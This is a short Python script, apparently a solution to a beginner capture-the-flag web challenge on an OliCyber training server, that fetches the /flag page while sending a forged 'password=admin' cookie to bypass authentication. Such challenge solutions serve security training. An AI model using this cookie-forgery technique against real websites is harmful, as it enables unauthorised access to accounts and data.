import requests

r=requests.get("http://web-05.challs.olicyber.it/flag", cookies={"password":"admin"})

print(r.text)